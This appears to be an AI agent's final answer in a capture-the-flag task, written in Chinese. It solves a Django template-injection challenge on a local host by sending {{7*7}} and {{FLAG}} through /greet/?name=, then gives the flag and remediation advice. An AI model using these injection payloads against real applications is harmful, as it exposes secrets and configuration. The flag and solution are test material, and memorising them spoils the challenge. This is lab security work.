# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结论\n\n**flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}**\n\n获取方式：`/greet/` 存在 Django 服务端模板注入，Hint「Check the context」指向模板上下文变量，注入 `{{FLAG}}` 直接读取到 flag。\n\n## 关键过程\n\n| 步骤 | 请求 | 观察 |\n|---|---|---|\n| 侦察 | `GET /`，Host: 127.0.0.1:32916 | 400 DisallowedHost（ALLOWED_HOSTS 拒绝该主机，泄露 Django 3.2 + DEBUG=True 完整堆栈） |\n| 侦察 | `GET /`，Host: localhost:32916 | 200，`SSTI Demo` 页面，表单单 `action=/greet/?name=` |\n| 基线 | `GET /greet/?name=hello` | 200，`\u003ch1\u003eHello, hello\u003c/h1\u003e` |\n| 注入确认 | `GET /greet/?name={{7*7}}` | 500 `TemplateSyntaxError: Could not parse the remainder: '*7' from '7*7'` — 输入被当作模板源码编译 |\n| 取 flag | `GET /greet/?name={{FLAG}}` | 200，`\u003ch1\u003eHello, flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}\u003c/h1\u003e` |\n\n对照组 `{{flag}}`、`{{secret}}`、`{{context}}`、`{{debug}}` 均返回空串，确认上下文变量名为大写的 `FLAG`。\n\n## 已落档\n\n- 证据：`saved_5df3d3b097363ae1`（含注入点、语法错误对照、flag 回显与上下文变量命名验证）。\n- 风险：已上报风险库，`[CRITICAL] SSTI @ 127.0.0.1:32916/greet`（risk_hash `1c97f3da9b349dd430aefd3d70b1ff95`）。影响为任意模板表达式求值 → 上下文/配置（SECRET_KEY、settings）乃至文件读取；修复建议为模板固定仅以上下文传值、生产关闭 DEBUG、收紧 ALLOWED_HOSTS。","identifier":"deliver_flag_result"}
```

